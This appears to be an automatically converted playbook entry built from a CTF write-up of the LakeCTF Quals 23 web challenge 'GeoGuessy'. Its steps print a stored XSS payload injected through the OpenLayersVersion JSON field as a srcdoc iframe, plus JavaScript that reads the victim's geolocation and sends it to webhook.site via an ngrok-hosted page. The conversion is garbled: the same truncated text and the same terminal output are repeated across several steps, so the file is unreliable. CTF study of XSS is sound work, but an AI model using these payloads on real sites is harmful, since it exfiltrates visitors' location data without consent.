---
id: challenge-geoguessy-778ece
name: GeoGuessy
description: Contributor: @siunam, @ani, @charif, @d4rk, @kroot, @mixy1, @Seb, @Colonneil, @flocto, @Foo, @M0ud4, @mirkhoff, @null_awe, @SuperBeetleGamer 11 solves / 472 points Author: pilvar Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★
category: web
triggers: [geoguessy, xss, lakectf quals 23]
tools: [file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-96ff2743fd1c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# GeoGuessy

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-96ff2743fd1c.json` (`TECH-A8731778618DB2C9`)
**Source validation:** `imported`

## When to use

- GeoGuessy
- xss
- LakeCTF Quals 23

## Steps

### 1. Enumeration

Home page: In here, we can either login to an account or register a new one. When we clicked the "Login" button, it brings us to /login: Hmm... We need a secret token to login. How about the "Register" button? When we clicked that button, it'll bring us to /register, which will set a new cookie called token, generate a random username, and a secret token. Let's click the "home" button! In here, we can see that there's a button called "Create new challenge", and a link called "Settings", which re Documented artifact: { "latitude":46.557867544393076, "longitude":46.126174004122106, "img":"", "OpenLayersVersion":"2.10", "winText":"" }

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:09(HKT)] └> file handout.tar.gz handout.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10741760 ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:11(HKT)] └> tar xf handout.tar.gz ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:14(HKT)] └> ls -lah handout total 20K drwxr-xr-x 3 siunam nam 4.0K Nov 5 00:15 . drwxr-xr-x 3 siunam nam 4.0K Nov 6 13:19 .. 

### 2. Enumeration (command 2)

Home page: In here, we can either login to an account or register a new one. When we clicked the "Login" button, it brings us to /login: Hmm... We need a secret token to login. How about the "Register" button? When we clicked that button, it'll bring us to /register, which will set a new cookie called token, generate a random username, and a secret token. Let's click the "home" button! In here, we can see that there's a button called "Create new challenge", and a link called "Settings", which re Documented artifact: { "username":"DefiniteCriticism3726", "duelID":"610d48948375bb2f2da7429a8c9cf909" }

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:09(HKT)] └> file handout.tar.gz handout.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10741760 ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:11(HKT)] └> tar xf handout.tar.gz ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:14(HKT)] └> ls -lah handout total 20K drwxr-xr-x 3 siunam nam 4.0K Nov 5 00:15 . drwxr-xr-x 3 siunam nam 4.0K Nov 6 13:19 .. 

### 3. Enumeration (command 3)

Home page: In here, we can either login to an account or register a new one. When we clicked the "Login" button, it brings us to /login: Hmm... We need a secret token to login. How about the "Register" button? When we clicked that button, it'll bring us to /register, which will set a new cookie called token, generate a random username, and a secret token. Let's click the "home" button! In here, we can see that there's a button called "Create new challenge", and a link called "Settings", which re Documented artifact: has challenged you to a game! Click here to play!

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:09(HKT)] └> file handout.tar.gz handout.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10741760 ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:11(HKT)] └> tar xf handout.tar.gz ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|13:19:14(HKT)] └> ls -lah handout total 20K drwxr-xr-x 3 siunam nam 4.0K Nov 5 00:15 . drwxr-xr-x 3 siunam nam 4.0K Nov 6 13:19 .. 

### 4. Geolocate the Bot With Stored XSS

Setup a static web server that hosting this payload.html geolocate JavaScript code: When the bot visit this payload.html, it'll send its longitude and latitude to our webhook URL. Use Ngrok to port forward our static web server to the internet: Create a new challenge with the XSS payload, and grab the challenge ID: XSS payload in OpenLayersVersion: Convert HTML entities back to text: In this XSS payload, we inject the srcdoc attribute into the tag. Inside that srcdoc attribute, we create a new e Documented artifact: function sendDataToWebhook(bodyData) { navigator.sendBeacon("https://webhook.site/", bodyData); } function onsuccess(position) { sendDataToWebhook(`${position.coords.longitude} ${position.coords.latitude}`); } function onerror(error) { sendDataToWebhook(`${error.code} ${error.message}`); } function geolocate(){ navigator.geolocation.getCurrentPosition(onsuccess, onerror, {enableHighAccuracy:true}); } geolocate()

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|0:47:45(HKT)] └> ngrok http 80 [...] Forwarding https://ed80-{Redacted}.ngrok-free.app -> http://localhost:80 [...]

### 5. Geolocate the Bot With Stored XSS (command 2)

Setup a static web server that hosting this payload.html geolocate JavaScript code: When the bot visit this payload.html, it'll send its longitude and latitude to our webhook URL. Use Ngrok to port forward our static web server to the internet: Create a new challenge with the XSS payload, and grab the challenge ID: XSS payload in OpenLayersVersion: Convert HTML entities back to text: In this XSS payload, we inject the srcdoc attribute into the tag. Inside that srcdoc attribute, we create a new e Documented artifact: { "latitude":37.507338192034396, "longitude":145.6575352656073, "img":"foobar", "OpenLayersVersion":"2.13\"srcdoc=\"&lt;iframe src&equals;&quot;https&colon;&sol;&sol;ed80-{Redacted}&period;ngrok-free&period;app&sol;payload&period;html&quot; allow&equals;&quot;geolocation &ast;&quot;&gt;&lt;&sol;iframe&gt;\" allow=\"geolocation *\"", "winText":"blah" }

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|0:47:45(HKT)] └> ngrok http 80 [...] Forwarding https://ed80-{Redacted}.ngrok-free.app -> http://localhost:80 [...]

### 6. Geolocate the Bot With Stored XSS (command 3)

Setup a static web server that hosting this payload.html geolocate JavaScript code: When the bot visit this payload.html, it'll send its longitude and latitude to our webhook URL. Use Ngrok to port forward our static web server to the internet: Create a new challenge with the XSS payload, and grab the challenge ID: XSS payload in OpenLayersVersion: Convert HTML entities back to text: In this XSS payload, we inject the srcdoc attribute into the tag. Inside that srcdoc attribute, we create a new e Documented artifact: "srcdoc="&lt;iframe src&equals;&quot;https&colon;&sol;&sol;ed80-{Redacted}&period;ngrok-free&period;app&sol;payload&period;html&quot; allow&equals;&quot;geolocation &ast;&quot;&gt;&lt;&sol;iframe&gt;" allow="geolocation *"

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LakeCTF-Quals-23/web/GeoGuessy)-[2023.11.06|0:47:45(HKT)] └> ngrok http 80 [...] Forwarding https://ed80-{Redacted}.ngrok-free.app -> http://localhost:80 [...]

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
